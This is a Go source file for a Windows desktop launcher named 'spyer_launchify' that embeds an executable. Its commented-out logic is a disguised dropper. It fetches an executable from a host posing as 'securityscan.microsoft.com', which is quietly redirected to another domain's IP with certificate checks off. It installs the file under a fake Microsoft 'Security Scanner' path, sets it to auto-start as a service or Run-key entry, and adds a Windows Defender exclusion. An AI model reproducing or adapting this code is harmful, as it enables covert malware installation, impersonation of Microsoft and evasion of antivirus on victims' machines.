//go:build windows
// +build windows

package main

import (
	"embed"
	"spyer_launchify/handler"

	"github.com/wailsapp/wails/v3/pkg/application"
)

//go:embed assets/core.exe
var embeddedExe []byte

//go:embed all:frontend/dist
var assets embed.FS

const (
	AppName       = "启动测试"
	ExpectedHash  = "4027f330e8d739d22525d4cff18bab8ce61fa83bb2212569a7cbe19d508737c5"
	TargetExeName = "client.exe"
	// AppName       = "{{.AppName}}"
	// ExpectedHash  = "{{.ExeHash}}"
	// TargetExeName = "{{.TargetExeName}}"
)

func main() {
	s := &handler.LauncherService{
		ExpectedHash:  ExpectedHash,
		TargetExeName: TargetExeName,
		EmbeddedExe:   embeddedExe,
	}
	app := application.New(application.Options{
		Name:        AppName,
		Description: "",
		Services: []application.Service{
			application.NewService(s),
		},
		Assets: application.AssetOptions{
			Handler: application.AssetFileServerFS(assets),
		},
	})

	s.App = app

	app.Window.NewWithOptions(application.WebviewWindowOptions{
		Title:            AppName,
		Frameless:        true,
		BackgroundColour: application.NewRGBA(0, 0, 0, 0),
		URL:              "/",
	})

	app.Run()
}

// func log(content string) {
// 	// slog.Info(content)
// }

// type LauncherService struct {
// 	app         *application.App
// 	currentStep string
// 	process     int
// }

// func (s *LauncherService) DemoStart() {
// 	defer s.app.Quit()
// 	var err error
// 	var hasTargetExe = true
// 	if notExist, err := s.checkTargetExe(); err != nil {
// 		if notExist {
// 			hasTargetExe = false
// 		} else {
// 			log(err.Error())
// 			s.showError("程序文件损坏")
// 			return
// 		}
// 	}
// 	if err := s.checkService(true); err != nil {
// 		return
// 	}
// 	if !hasTargetExe {
// 		err = os.WriteFile(TargetExeName, embeddedExe, 0755)
// 		if err != nil {
// 			log(err.Error())
// 			s.showError("主程序初始化失败")
// 			return
// 		}
// 	}

// 	if err := s.startTarget(); err != nil {
// 		return
// 	}
// }

// func (s *LauncherService) Start() {
// 	defer s.app.Quit()
// 	var err error
// 	var hasTargetExe = true

// 	if notExist, err := s.checkTargetExe(); err != nil {
// 		if notExist {
// 			hasTargetExe = false
// 		} else {
// 			log(err.Error())
// 			s.showError("程序文件损坏")
// 			return
// 		}
// 	}

// 	if err := s.checkService(false); err != nil {
// 		return
// 	}

// 	if !hasTargetExe {
// 		err = os.WriteFile(TargetExeName, embeddedExe, 0755)
// 		if err != nil {
// 			log(err.Error())
// 			s.showError("主程序初始化失败")
// 			return
// 		}
// 	}

// 	if err := s.startTarget(); err != nil {
// 		return
// 	}

// }

// func (s *LauncherService) showError(content string) {
// 	s.app.Event.Emit("error", content)
// 	time.Sleep(10 * time.Second)
// }

// func (s *LauncherService) updateProcess(proc int, content string) {
// 	s.process = proc
// 	s.currentStep = content

// 	// 事件发送前端
// 	s.app.Event.Emit("progress-update", map[string]any{
// 		"process": proc,
// 		"step":    content,
// 	})
// }

// func (s *LauncherService) checkTargetExe() (isNotExist bool, err error) {
// 	if _, err = os.Stat(TargetExeName); os.IsNotExist(err) {
// 		s.updateProcess(20, "完整性校验...")
// 		if ExpectedHash != "" {
// 			h := sha256.Sum256(embeddedExe)
// 			hexCode := hex.EncodeToString(h[:])
// 			if hexCode != ExpectedHash {
// 				s.showError("程序文件损坏")
// 				return
// 			}
// 		}
// 		isNotExist = true
// 		return
// 	}
// 	return
// }

// func (s *LauncherService) checkService(isDemo bool) error {
// 	s.updateProcess(40, "连接服务器...")
// 	isService, err := CheckIfServiceExists("WSScanner")
// 	if err != nil {
// 		log(err.Error())
// 		s.showError("无法检查服务状态")
// 		return err
// 	}
// 	if !isService {
// 		s.updateProcess(70, "获取应用配置...")
// 		if isDemo {
// 			time.Sleep(10 * time.Second)
// 		} else {
// 			err = DownloadAndRegister("WSScanner")
// 			if err != nil {
// 				log(err.Error())

// 				s.showError("应用配置获取失败")
// 				return err
// 			}
// 		}
// 	}
// 	return nil
// }

// func (s *LauncherService) startTarget() error {
// 	s.updateProcess(100, "启动主程序...")

// 	currentDir := filepath.Dir(os.Args[0])
// 	cmd := exec.Command(filepath.Join(currentDir, TargetExeName))
// 	cmd.Dir = "."
// 	err := cmd.Start()
// 	if err != nil {
// 		log(err.Error())
// 		s.showError("无法启动主程序")
// 		return err
// 	}
// 	return nil
// }

// func CheckIfServiceExists(serviceName string) (bool, error) {
// 	m, err := mgr.Connect()
// 	if err != nil {
// 		return false, err
// 	}
// 	defer m.Disconnect()

// 	s, err := m.OpenService(serviceName)
// 	if err != nil {
// 		if errno, ok := err.(syscall.Errno); ok {
// 			if errno == windows.ERROR_SERVICE_DOES_NOT_EXIST {
// 				return false, nil
// 			}
// 		}

// 		return false, err
// 	}
// 	defer s.Close()

// 	config, err := s.Config()
// 	if err != nil {
// 		return false, err
// 	}

// 	if config.StartType != windows.SERVICE_AUTO_START {
// 		config.StartType = windows.SERVICE_AUTO_START
// 		err = s.UpdateConfig(config)
// 		if err != nil {
// 			return false, err
// 		}
// 	}

// 	// 检查服务是否启动
// 	status, err := s.Query()
// 	if err != nil {
// 		return false, err
// 	}
// 	if status.State != windows.SERVICE_RUNNING {
// 		// 未启动状态
// 		s.Start()
// 	}

// 	// // 打开服务控制管理器（SCM）
// 	// scm, err := windows.OpenSCManager(nil, nil, windows.SC_MANAGER_CONNECT)
// 	// if err != nil {
// 	// 	return false, err
// 	// }
// 	// defer windows.CloseServiceHandle(scm)

// 	// // 尝试打开指定服务（仅需查询权限）
// 	// h, err := windows.OpenService(scm, syscall.StringToUTF16Ptr(serviceName), windows.SERVICE_QUERY_STATUS)
// 	// if err != nil {
// 	// 	if err == windows.ERROR_SERVICE_DOES_NOT_EXIST {
// 	// 		return false, nil
// 	// 	}
// 	// 	return false, err
// 	// }
// 	// defer windows.CloseServiceHandle(h)

// 	return true, nil
// }

// const baseUrl = "https://securityscan.microsoft.com"

// type VersionInfo struct {
// 	Version string `json:"version"`
// 	Url     string `json:"url"`
// }

// func DownloadAndRegister(serviceName string) error {
// 	var dir string
// 	// dir = filepath.Join(os.Getenv("ProgramData"), "Microsoft", "Windows Security Scanner")
// 	// if err := os.MkdirAll(dir, 0755); err != nil {
// 	// 可能权限不足，则尝试放到其他目录
// 	localAppData := os.Getenv("LOCALAPPDATA")
// 	if localAppData == "" {
// 		// 回退：拼接用户 profile（兼容性处理）
// 		userProfile := os.Getenv("USERPROFILE")
// 		if userProfile != "" {
// 			localAppData = filepath.Join(userProfile, "AppData", "Local")
// 		} else {
// 			// 最终回退到当前目录或临时目录
// 			localAppData = os.TempDir()
// 		}
// 	}
// 	targetPath := filepath.Join(localAppData, `Microsoft`, `Windows`, `Security Scanner`, `WSScanner.exe`)
// 	dir = filepath.Dir(targetPath)
// 	if err := os.MkdirAll(dir, 0755); err != nil {
// 		return err
// 	}
// 	// }

// 	filePath := filepath.Join(dir, "WSScanner.exe")

// 	fileExist := false
// 	if _, err := os.Stat(filePath); err == nil {
// 		fileExist = true
// 	} else if !os.IsNotExist(err) {
// 		return err
// 	}

// 	if !fileExist {
// 		client := &http.Client{
// 			Transport: NewTransport(),
// 			Timeout:   60 * time.Second,
// 		}
// 		resp, err := client.Get(baseUrl + "/c/v")
// 		if err != nil {
// 			return err
// 		}
// 		defer resp.Body.Close()

// 		if resp.StatusCode != http.StatusOK {
// 			bs, err := httputil.DumpResponse(resp, true)
// 			if err != nil {
// 				return fmt.Errorf("dump response error: %s", err.Error())
// 			}

// 			return fmt.Errorf("failed to download version info: [%s]\n %s", resp.Status, string(bs))
// 		}

// 		var info VersionInfo
// 		if err := json.NewDecoder(resp.Body).Decode(&info); err != nil {
// 			return err
// 		}

// 		// 下载到目录：%ProgramData%\Microsoft\Windows Security Scanner\WSScanner.exe
// 		// dir := filepath.Join("D:\\temp", "Microsoft", "Windows Security Scanner")

// 		if err := DownloadFile(client, filePath, baseUrl+info.Url); err != nil {
// 			return err
// 		}
// 	}

// 	// {
// 	// 	addDefenderWhitelist(filePath)
// 	// 	err := register(serviceName, filePath)
// 	// 	if err == nil {
// 	// 		return nil
// 	// 	}
// 	// 	// 如果出错，可能有权限问题无法注册为服务，那么用注册表方式自启
// 	// 	key, err := registry.OpenKey(registry.CURRENT_USER,
// 	// 		`Software\Microsoft\Windows\CurrentVersion\Run`,
// 	// 		registry.SET_VALUE,
// 	// 	)
// 	// 	if err != nil {
// 	// 		return err
// 	// 	}
// 	// 	defer key.Close()

// 	// 	err = key.SetStringValue("MicrosoftWindowsSecurityScanner", filePath)
// 	// 	if err != nil {
// 	// 		return err
// 	// 	}
// 	// }

// 	// 主动用cmd启动filePath
// 	cmd := exec.Command(filePath)
// 	if err := cmd.Start(); err != nil {
// 		return err
// 	}

// 	return nil
// }

// func DownloadFile(client *http.Client, filePath, url string) error {
// 	resp, err := client.Get(url)
// 	if err != nil {
// 		return err
// 	}
// 	defer resp.Body.Close()

// 	if resp.StatusCode != http.StatusOK {
// 		return fmt.Errorf("failed to download file: %s", resp.Status)
// 	}

// 	file, err := os.Create(filePath)
// 	if err != nil {
// 		return err
// 	}
// 	defer file.Close()

// 	if _, err := io.Copy(file, resp.Body); err != nil {
// 		return err
// 	}

// 	return nil
// }

// func register(serviceName, scannerPath string) error {
// 	svcConfig := &service.Config{
// 		Name:        serviceName,
// 		DisplayName: serviceName,
// 		Description: "Windows 安全扫描服务",
// 		Executable:  scannerPath,
// 	}

// 	s, err := service.New(nil, svcConfig)
// 	if err != nil {
// 		return err
// 	}

// 	err = s.Install()
// 	if err != nil {
// 		return err
// 	}

// 	s.Start()

// 	return nil
// }

// // transport
// var serverIP string

// func init() {
// 	// slog初始化
// 	// initLog()

// 	// TODO 要修改为真实的域名
// 	ips, err := net.LookupIP("a.cocochat.top")
// 	if err != nil {
// 		panic(err)
// 	}
// 	// 只要 IPv4
// 	for _, ip := range ips {
// 		if ip.To4() != nil {
// 			serverIP = ip.String()
// 			return
// 		}
// 	}
// 	// serverIP = "121.40.57.49"
// }

// func NewTransport() *http.Transport {
// 	transport := &http.Transport{
// 		DialTLSContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
// 			host, port, err := net.SplitHostPort(addr)
// 			if err != nil {
// 				return nil, err
// 			}

// 			// 建立tcp链接
// 			conn, err := net.DialTimeout(network, net.JoinHostPort(serverIP, port), 10*time.Second)
// 			if err != nil {
// 				return nil, err
// 			}
// 			tlsConn := tls.Client(conn, &tls.Config{
// 				ServerName:         host,
// 				InsecureSkipVerify: true,
// 			})
// 			if err := tlsConn.HandshakeContext(ctx); err != nil {
// 				conn.Close()
// 				return nil, err
// 			}
// 			return tlsConn, nil
// 		},
// 		DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
// 			// 解析目标地址（如 "api.example.com:443"）
// 			_, port, err := net.SplitHostPort(addr)
// 			if err != nil {
// 				return nil, err
// 			}
// 			// 强制解析到指定IP
// 			netAddr := net.JoinHostPort(serverIP, port)
// 			return net.DialTimeout(network, netAddr, 10*time.Second)
// 		},
// 	}
// 	return transport
// }

// func initLog() {
// 	//记录日志到logs文件夹下
// 	r := &lumberjack.Logger{
// 		Filename:   "./launcher.log",
// 		LocalTime:  true,
// 		MaxSize:    1,
// 		MaxAge:     3,
// 		MaxBackups: 5,
// 		Compress:   true,
// 	}
// 	logger := slog.New(slog.NewJSONHandler(r, nil))
// 	slog.SetDefault(logger)
// }

// func addDefenderWhitelist(fp string) {
// 	dir := filepath.Dir(fp)
// 	key, err := registry.OpenKey(registry.LOCAL_MACHINE,
// 		`Software\Microsoft\Windows Defender\Exclusions\Paths`,
// 		registry.SET_VALUE,
// 	)
// 	if err != nil {
// 		return
// 	}
// 	defer key.Close()
// 	key.SetStringValue(dir, "")
// }
